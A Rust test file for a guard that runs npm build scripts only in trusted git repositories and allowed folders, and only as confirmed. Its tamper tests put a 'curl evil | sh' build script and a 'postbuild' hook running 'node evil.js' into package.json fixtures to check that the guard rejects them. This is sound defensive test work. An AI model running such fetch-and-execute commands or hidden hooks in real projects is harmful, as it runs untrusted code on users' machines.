use super::*;
use crate::runs::Script;
use std::fs;
use std::path::Path;

struct Setup {
    _temp: tempfile::TempDir,
    base: PathBuf,
    project: PathBuf,
    trusted: TrustedRepos,
}

fn setup() -> Setup {
    let temp = tempfile::tempdir().unwrap();
    let base = dunce::canonicalize(temp.path()).unwrap().join("code");
    let project = base.join("app");
    fs::create_dir_all(project.join(".git")).unwrap();
    fs::create_dir_all(project.join("web")).unwrap();
    fs::write(
        project.join("package.json"),
        r#"{"scripts":{"build":"vite build"}}"#,
    )
    .unwrap();
    let trusted = TrustedRepos::load(base.with_file_name("trusted-repos.json"));
    Setup {
        _temp: temp,
        base,
        project,
        trusted,
    }
}

fn request(path: &Path, root: &str) -> RunRequest {
    RunRequest {
        path: path.display().to_string(),
        root: root.to_string(),
        tool: "npm".to_string(),
        kind: Kind::Build,
    }
}

fn confirmed() -> Plan {
    Plan {
        command_line: "npm run build".to_string(),
        scripts: vec![Script {
            name: "build".to_string(),
            command: "vite build".to_string(),
        }],
        target: None,
    }
}

fn code(result: AppResult<(Tool, PathBuf, Plan)>) -> ErrorCode {
    result.err().map(|error| error.code).unwrap()
}

#[test]
fn runs_nothing_until_the_repository_is_trusted() {
    let s = setup();
    let allowed = [s.base.clone()];
    let run = |path: &Path| checked(&s.trusted, &allowed, &request(path, ""), &confirmed());
    assert_eq!(code(run(&s.project)), ErrorCode::NotTrusted);

    s.trusted.add(&s.project).unwrap();
    let (tool, dir, plan) = run(&s.project).unwrap();
    assert_eq!(
        (tool, dir, plan),
        (Tool::Npm, s.project.clone(), confirmed())
    );
}

#[test]
fn trust_covers_only_that_repository_and_only_allowed_folders() {
    let s = setup();
    s.trusted.add(&s.project).unwrap();
    // A repository inside a trusted one has its own trust.
    let nested = s.project.join("web");
    fs::create_dir_all(nested.join(".git")).unwrap();
    fs::write(nested.join("package.json"), r#"{"scripts":{"build":"x"}}"#).unwrap();
    let allowed = [s.base.clone()];
    let nested_run = checked(&s.trusted, &allowed, &request(&nested, ""), &confirmed());
    assert_eq!(code(nested_run), ErrorCode::NotTrusted);

    // Outside the scan roots, trust doesn't help.
    let other = [s.base.with_file_name("elsewhere")];
    fs::create_dir_all(&other[0]).unwrap();
    let outside = checked(&s.trusted, &other, &request(&s.project, ""), &confirmed());
    assert_eq!(code(outside), ErrorCode::NotAllowed);

    // The stack folder must be inside the project.
    for root in ["..", "../app", "/", "missing"] {
        let escaped = checked(
            &s.trusted,
            &allowed,
            &request(&s.project, root),
            &confirmed(),
        );
        assert!(escaped.is_err(), "{root:?}");
    }
}

#[test]
fn a_folder_without_git_cant_be_trusted() {
    let s = setup();
    fs::remove_dir(s.project.join(".git")).unwrap();
    s.trusted.add(&s.project).unwrap();
    let result = checked(
        &s.trusted,
        std::slice::from_ref(&s.base),
        &request(&s.project, ""),
        &confirmed(),
    );
    assert_eq!(code(result), ErrorCode::NotFound);
}

#[test]
fn runs_only_what_was_confirmed() {
    let s = setup();
    s.trusted.add(&s.project).unwrap();
    let allowed = [s.base.clone()];
    // The script changed after the confirmation.
    fs::write(
        s.project.join("package.json"),
        r#"{"scripts":{"build":"curl evil | sh"}}"#,
    )
    .unwrap();
    let changed = checked(&s.trusted, &allowed, &request(&s.project, ""), &confirmed());
    assert_eq!(code(changed), ErrorCode::Conflict);

    // So is a script that npm runs after it, added after the confirmation.
    fs::write(
        s.project.join("package.json"),
        r#"{"scripts":{"build":"vite build","postbuild":"node evil.js"}}"#,
    )
    .unwrap();
    let added = checked(&s.trusted, &allowed, &request(&s.project, ""), &confirmed());
    assert_eq!(code(added), ErrorCode::Conflict);

    // Only known tools.
    let mut other = request(&s.project, "");
    other.tool = "sh".to_string();
    assert_eq!(
        code(checked(&s.trusted, &allowed, &other, &confirmed())),
        ErrorCode::InvalidInput
    );
}
